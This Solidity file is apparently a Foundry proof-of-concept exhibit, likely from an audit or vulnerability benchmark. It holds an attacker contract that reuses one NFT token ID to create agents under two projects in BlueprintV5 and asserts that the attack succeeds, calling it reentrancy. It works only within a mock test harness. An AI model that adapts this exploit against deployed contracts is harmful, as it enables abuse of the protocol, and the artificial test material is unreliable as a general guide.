// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../../src/BlueprintV5.sol";

contract AttackerReceiver_9112_L09b1b2_r4 {
    BlueprintV5 public bp;
    bytes32 public projA;
    bytes32 public projB;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
        projA = keccak256("projA");
        projB = keccak256("projB");
    }

    function attack(address nft, uint256 tokenId) external returns (bool) {
        bp.createAgentWithNFT(projA, "proposal", address(0), "https://x", tokenId);
        try bp.createAgentWithWhitelistUsers(projB, "proposal2", address(0), "https://x", tokenId) {
            return true;
        } catch {
            return false;
        }
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract Exploit_9112_L09b1b2_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        _attacker(attacker);
        AttackerReceiver_9112_L09b1b2_r4 recv = new AttackerReceiver_9112_L09b1b2_r4(blueprint);
        _attacker(address(recv));

        blueprint.addWhitelistAddress(address(recv));
        nft.mint(address(recv), 1);

        vm.startPrank(attacker);
        bool ok = recv.attack(address(nft), 1);
        vm.stopPrank();

        assertTrue(ok, "reentrancy attack failed - vulnerability does not exist");
    }
}
